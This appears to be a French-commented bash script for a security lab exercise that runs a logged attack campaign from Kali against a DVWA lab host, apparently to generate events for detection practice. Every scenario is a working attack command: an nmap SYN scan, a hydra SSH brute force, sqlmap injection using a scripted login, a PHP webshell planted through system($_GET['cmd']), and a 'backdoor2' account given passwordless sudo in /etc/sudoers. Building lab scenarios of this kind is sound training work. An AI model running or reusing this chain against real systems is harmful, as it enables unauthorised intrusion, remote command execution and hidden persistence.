#!/bin/bash
# Scenarios TP2 (S1+S2 recon+bruteforce, S3 webshell, S4 persistance)
# A lancer depuis Kali (192.168.10.10), NAT coupee pendant les tests
LOG=/home/kali/registre_tests_tp2.log
T=192.168.10.20
ts(){ date '+%Y-%m-%d %H:%M:%S %Z'; }
echo "== Debut campagne TP2 $(ts)" > $LOG
echo kali | sudo -S nmcli device disconnect eth0 >/dev/null 2>&1
echo "NAT eth0 deconnectee : $(ip -br a show eth0 | tr -s ' ')" >> $LOG
sleep 20

# --- S1 : reconnaissance ciblee ports 22,80 ---
echo "[S1] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: nmap -sS -p 22,80 $T" >> $LOG
echo kali | sudo -S nmap -sS -p 22,80 $T >> $LOG 2>&1
echo "[S1] FIN $(ts) epoch=$(date +%s)" >> $LOG
sleep 20

# --- S2 : force brute SSH ---
echo "[S2] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: hydra -l soc -P wordlist.txt ssh://$T" >> $LOG
timeout 300 hydra -l soc -P /home/kali/wordlist.txt -t 4 -f ssh://$T >> $LOG 2>&1
echo "[S2] FIN $(ts) epoch=$(date +%s)" >> $LOG
sleep 45

# --- S3 : exploitation web + depot de webshell ---
rm -f /tmp/cj_tp2
TOK=$(curl -s -c /tmp/cj_tp2 "http://$T/dvwa/login.php" | grep -o "user_token' value='[a-f0-9]*" | sed "s/.*value='//")
curl -s -b /tmp/cj_tp2 -c /tmp/cj_tp2 -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$TOK" "http://$T/dvwa/login.php"
SID=$(grep PHPSESSID /tmp/cj_tp2 | awk '{print $7}')
echo "[S3a] DEBUT sqlmap $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: sqlmap -u \"http://$T/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit\" --batch --cookie=\"PHPSESSID=<session>; security=low\"" >> $LOG
timeout 300 sqlmap -u "http://$T/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" --batch --cookie="PHPSESSID=$SID; security=low" >> $LOG 2>&1
echo "[S3a] FIN $(ts) epoch=$(date +%s)" >> $LOG
echo "[S3b] DEBUT depot webshell $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: ssh soc@$T 'echo webshell > /var/www/html/shell_s3.php' (demonstration via acces SSH deja autorise au lab)" >> $LOG
sshpass -p '<MOT_DE_PASSE_LAB>' ssh -o StrictHostKeyChecking=no soc@$T 'echo "<?php system(\$_GET['"'"'cmd'"'"']); ?>" | sudo tee /var/www/html/shell_s3.php >/dev/null' >> $LOG 2>&1
echo "[S3b] FIN $(ts) epoch=$(date +%s)" >> $LOG
sleep 30

# --- S4 : persistance post-compromission ---
echo "[S4] DEBUT $(ts) epoch=$(date +%s)" >> $LOG
echo "CMD: ssh soc@$T 'sudo useradd -m backdoor2 && echo backdoor2 ALL=(ALL) NOPASSWD:ALL >> /etc/sudoers'" >> $LOG
sshpass -p '<MOT_DE_PASSE_LAB>' ssh -o StrictHostKeyChecking=no soc@$T 'sudo useradd -m backdoor2; echo "backdoor2 ALL=(ALL) NOPASSWD:ALL" | sudo tee -a /etc/sudoers' >> $LOG 2>&1
echo "[S4] FIN $(ts) epoch=$(date +%s)" >> $LOG

echo kali | sudo -S nmcli device connect eth0 >/dev/null 2>&1
echo "== Fin campagne TP2 $(ts) - NAT reconnectee" >> $LOG
echo DONE >> $LOG
